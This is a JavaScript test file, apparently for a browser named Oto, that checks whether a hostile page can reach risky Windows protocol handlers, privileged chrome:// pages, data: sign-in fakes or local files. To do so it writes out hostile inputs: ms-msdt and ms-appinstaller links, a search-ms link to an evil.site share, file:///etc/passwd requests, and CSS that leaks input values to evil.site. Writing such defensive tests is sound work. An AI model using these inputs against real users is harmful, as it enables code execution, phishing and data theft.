'use strict';
// (1.9.21) A hostile web page tries Oto's edges: links to risky Windows apps, app links after one was answered,
// clicking Allow the instant a question shows, and Chromium's own privileged pages.
module.exports = async (t) => {
  const { BrowserWindow } = require('electron');
  const win = BrowserWindow.fromWebContents(t.ui);
  await t.open('http://fine.site/');
  for (let i = 0; i < 20; i++) { if (win && !win.isDestroyed()) { win.show(); win.focus(); } await t.js('(V.get(activeTab().id).wv.focus(), 1)'); await t.sleep(80); if (await t.js('V.get(activeTab().id).wv.executeJavaScript("document.hasFocus()")')) break; }
  const q = async (ms = 2500) => { let a = null; for (let i = 0; i < ms / 100 && !a; i++) { await t.sleep(100); a = await t.js('permQueue[0] ? JSON.stringify({ id: permQueue[0].id, permission: permQueue[0].permission, url: permQueue[0].externalURL || "" }) : null'); } return a ? JSON.parse(a) : null; };
  const go = (u) => t.js(`(V.get(activeTab().id).wv.executeJavaScript(${JSON.stringify(`location.href = ${JSON.stringify(u)}; 1`)}, true).catch(() => {}), 1)`);
  const clearQ = () => t.js('(permQueue.splice(0).forEach((p) => oto.replyPermission(p.id, false)), showNextPerm(), 1)');

  // 1. risky Windows link types are refused outright: no question at all
  const risky = {};
  for (const u of ['ms-msdt:/id PCWDiagnostic /skip force', 'search-ms:query=invoice&crumb=location:\\\\evil.site\\share', 'ms-officecmd:{"id":3}', 'file:///C:/Windows/System32/calc.exe', 'ms-appinstaller:?source=http://evil.site/x.appinstaller']) {
    await go(u); const a = await q(1200); risky[u.split(':')[0]] = a ? 'ASKED' : 'refused'; await clearQ();
  }
  t.check('links to risky Windows apps (ms-msdt, search-ms, ms-officecmd, file, ms-appinstaller) are refused without a question', Object.values(risky).every((v) => v === 'refused'), JSON.stringify(risky));

  // 2. app links are asked per kind: blocking "flstudio" doesn't decide "steam", and the answer is saved for that kind only
  await go('flstudio://unlock?x=1'); const a1 = await q();
  if (a1) await t.js(`(answerPerm(false), 1)`);
  await t.sleep(300);
  await go('steam://run/1'); const a2 = await q();
  await clearQ();
  const saved = JSON.parse(await t.js('oto.listPermissions().then((l) => JSON.stringify(Object.keys(l).filter((k) => /openExternal/.test(k))))'));
  t.check('app links are asked and remembered per kind ("flstudio" answered, "steam" still asked)', a1 && /^flstudio/.test(a1.url) && a2 && /^steam/.test(a2.url) && saved.includes('http://fine.site|openExternal:flstudio') && !saved.some((k) => /\|openExternal$/.test(k)), JSON.stringify({ a1, a2, saved }));

  // 3. Allow can't be clicked the instant a question shows (a page asking right under your second click)
  await t.js("(V.get(activeTab().id).wv.executeJavaScript(\"Notification.requestPermission(); 1\", true).catch(() => {}), 1)");
  const n = await q();
  const early = await t.js("($('#permAllow').click(), permQueue.length)");
  await t.sleep(900);
  const late = await t.js("($('#permAllow').click(), permQueue.length)");
  const np = JSON.parse(await t.js('oto.listPermissions().then((l) => JSON.stringify(l))'));
  t.check('Allow does nothing for the first moment a question shows, then works', n && n.permission === 'notifications' && early === 1 && late === 0 && np['http://fine.site|notifications'] === true, JSON.stringify({ n, early, late, saved: np['http://fine.site|notifications'] }));
  await t.js("oto.setPermission('http://fine.site|notifications', null)");

  // 4. Chromium's own pages can't be reached from a page: not by navigating, a popup or a frame
  const url = () => t.js('V.get(activeTab().id).wv.getURL()');
  const tabsBefore = await t.js('S.tabs.length');
  const res = {};
  for (const u of ['chrome://gpu', 'chrome://settings', 'devtools://devtools/bundled/inspector.html', 'chrome://version']) {
    await go(u); await t.sleep(700); res[`nav ${u}`] = await url();
  }
  await t.page("window.open('chrome://gpu'); window.open('devtools://devtools/bundled/inspector.html'); 1"); await t.sleep(1200);
  const popped = BrowserWindow.getAllWindows().filter((w) => { try { return /^(chrome|devtools):/.test(w.webContents.getURL()); } catch { return false; } }).length;
  await t.page("const f = document.createElement('iframe'); f.src = 'chrome://gpu'; document.body.append(f); 1"); await t.sleep(900);
  const framed = await t.page("(() => { try { const d = document.querySelector('iframe').contentDocument; return d && /chrome|gpu/i.test(d.URL + (d.body ? d.body.innerText.slice(0, 200) : '')) ? 'readable: ' + d.URL : 'blocked'; } catch (e) { return 'blocked'; } })()");
  t.check("a page can't open Chromium's own pages (chrome://, devtools://) by link, popup or frame", Object.values(res).every((u) => /^http:\/\/fine\.site/.test(u)) && popped === 0 && (await t.js('S.tabs.length')) === tabsBefore && framed === 'blocked', JSON.stringify({ res, popped, framed }));

  // 5. an HTML file saved from the web and opened from disk may open other local files, but not Chromium's own pages
  const fs = require('fs'), os = require('os'), path = require('path');
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'oto-hostile-'));
  fs.writeFileSync(path.join(dir, 'a.html'), '<h1>saved page</h1>'); fs.writeFileSync(path.join(dir, 'b.html'), '<h1>other file</h1>');
  const fa = require('url').pathToFileURL(path.join(dir, 'a.html')).href, fb = require('url').pathToFileURL(path.join(dir, 'b.html')).href;
  await t.open(fa, 1200);
  const fileRes = {};
  // (Chromium itself may swap the page for about:blank#blocked: either way the privileged page never opens)
  for (const u of ['chrome://gpu', `view-source:${fa}`, 'devtools://devtools/bundled/inspector.html']) { await t.js(`(loadIn(activeTab(), ${JSON.stringify(fa)}), 1)`); await t.sleep(800); await go(u); await t.sleep(700); const now = await url(); fileRes[u.split(':')[0]] = now === fa || /^about:blank/.test(now) ? 'stayed' : now; }
  await t.js(`(loadIn(activeTab(), ${JSON.stringify(fa)}), 1)`); await t.sleep(800);
  await go(fb); await t.sleep(900); fileRes.file = (await url()) === fb ? 'opened' : await url();
  t.check("a saved web page opened from disk can open other local files but not Chromium's own pages", fileRes.chrome === 'stayed' && fileRes['view-source'] === 'stayed' && fileRes.devtools === 'stayed' && fileRes.file === 'opened', JSON.stringify(fileRes));
  try { fs.rmSync(dir, { recursive: true, force: true }); } catch {}

  // 6. a page's console messages that ask Oto for things: a Glance only ever opens a web address (never a local file,
  // view-source: or a data: page), and the page-triggered screenshot needs the tab in front
  await t.open('http://fine.site/', 1200);
  await t.js("(S.settings.glanceMode = 'alt', applyGlanceMode(), 1)"); await t.sleep(300);
  const glanceFor = async (u) => { await t.js('(closeGlance(true), 1)'); await t.page(`console.log(${JSON.stringify('__oto_glance__' + u)}); 1`); await t.sleep(700); return t.js('glance ? glance.url : null'); };
  const gl = { file: await glanceFor('file:///etc/passwd'), data: await glanceFor('data:text/html,<h1>fake sign-in</h1>'), vs: await glanceFor('view-source:http://fine.site/'), web: await glanceFor('http://fine.site/?g=1') };
  await t.js("(closeGlance(true), S.settings.glanceMode = 'off', applyGlanceMode(), 1)");
  t.check('a page can only ask for a Glance of a web address (no local files, data: or view-source: pages)', gl.file === null && gl.data === null && gl.vs === null && /^http:\/\/fine\.site\/\?g=1/.test(gl.web || ''), JSON.stringify(gl));

  // 7. a page can't open a data: page (a classic fake sign-in trick) or javascript: as a new tab, by window.open or a link
  const tb = await t.js('S.tabs.length');
  await t.js(`(V.get(activeTab().id).wv.executeJavaScript("window.open('data:text/html,<h1>fake sign-in</h1>'); window.open('javascript:alert(1)'); const a = document.createElement('a'); a.href = 'data:text/html,<h1>x</h1>'; a.target = '_blank'; document.body.append(a); a.click(); 1", true).catch(() => {}), 1)`); await t.sleep(1500);
  const tabUrls = JSON.parse(await t.js('JSON.stringify(S.tabs.map((x) => x.url))'));
  t.check("a page can't open data: or javascript: pages as new tabs", !tabUrls.some((u) => /^(data|javascript):/i.test(u)) && (await t.js('S.tabs.length')) <= tb + 1, JSON.stringify(tabUrls));

  // 8. a page going full screen can't hide which site it is: Oto names it, above the page, and Esc leaves
  await t.open('http://fine.site/', 1200);
  const { webContents } = require('electron');
  const pwc = webContents.fromId(await t.js('V.get(activeTab().id).wv.getWebContentsId()'));
  await pwc.executeJavaScript('document.documentElement.requestFullscreen().then(() => 1, (e) => String(e))', true); await t.sleep(700);
  const note = JSON.parse(await t.js("JSON.stringify((() => { const n = document.getElementById('fsNote'); return n ? { open: n.matches(':popover-open'), text: n.textContent } : null; })())"));
  pwc.focus(); pwc.sendInputEvent({ type: 'keyDown', keyCode: 'Escape' }); pwc.sendInputEvent({ type: 'keyUp', keyCode: 'Escape' }); await t.sleep(700);
  const left = !(await pwc.executeJavaScript('!!document.fullscreenElement'));
  t.check('a full-screen page shows the real site and "Press Esc to exit" on top, and Esc leaves', note && note.open && /fine\.site is full screen/.test(note.text) && /Esc/.test(note.text) && left, JSON.stringify({ note, left }));

  // 9. your own CSS for Oto's window (it can also come from a backup or another device) can't load anything from the web
  const css = await t.js(`(() => { const keep = S.settings.userCss; S.settings.userCss = 'input[value^=a]{background:url(https://evil.site/a)} @import "https://evil.site/x.css"; b{background:image-set("https://evil.site/i" 1x)} i{background:url(data:image/png;base64,AA)}'; applyCustomization(); const t = document.getElementById('otoMods').textContent; S.settings.userCss = keep; applyCustomization(); return t; })()`);
  t.check("your own CSS can't load anything from the web into Oto's window (data: pictures still work)", !/url\(https|@import "|image-set\("/.test(css) && /url\(data:image\/png/.test(css), css.slice(-260));

  // 10. right-click "Open link in new tab" on a page's link to a local file or a data: page does nothing; web links work
  await t.open('http://fine.site/', 1200);
  const cwc = webContents.fromId(await t.js('V.get(activeTab().id).wv.getWebContentsId()'));
  const ctxOpen = async (linkURL) => { const n0 = await t.js('S.tabs.length'); cwc.emit('context-menu', { preventDefault() {} }, { x: 10, y: 10, linkURL, linkText: 'x', srcURL: '', mediaType: 'none', isEditable: false, editFlags: {}, selectionText: '' }); await t.sleep(300); await t.js('(oto.ctxDo("openBg"), 1)'); await t.sleep(900); const urls = JSON.parse(await t.js('JSON.stringify(S.tabs.map((x) => x.url))')); return { added: (await t.js('S.tabs.length')) - n0, last: urls[urls.length - 1] }; };
  const cx = { file: await ctxOpen('file:///etc/passwd'), data: await ctxOpen('data:text/html,<h1>fake</h1>'), chrome: await ctxOpen('chrome://settings'), web: await ctxOpen('http://fine.site/?ctx=1') };
  await t.js('(closeMenu && closeMenu(), 1)').catch(() => {});
  t.check('right-click "Open link in new tab" refuses local files, data: and browser pages from a web page, and opens web links', cx.file.added === 0 && cx.data.added === 0 && cx.chrome.added === 0 && cx.web.added === 1, JSON.stringify(cx));

  // 11. a burst of downloads waits for you ("wants to download multiple files"); Block stops them for the site
  await t.open('http://fine.site/', 1200);
  await t.js(`(V.get(activeTab().id).wv.executeJavaScript("for (let i = 0; i < 6; i++) { const a = document.createElement('a'); a.href = '/report.pdf?n=' + i; a.download = 'r' + i + '.pdf'; document.body.append(a); a.click(); } 1", true).catch(() => {}), 1)`);
  const burst = await q(4000);
  if (burst) await t.js('(answerPerm(false), 1)');
  await t.sleep(800);
  const dsaved = JSON.parse(await t.js('oto.listPermissions().then((l) => JSON.stringify(l))'));
  await t.js("oto.setPermission('http://fine.site|automaticDownloads', null)");
  await clearQ();
  t.check('a burst of downloads from a page asks first ("download multiple files"), and Block is remembered', burst && burst.permission === 'automaticDownloads' && dsaved['http://fine.site|automaticDownloads'] === false, JSON.stringify({ burst, saved: dsaved['http://fine.site|automaticDownloads'] }));
};
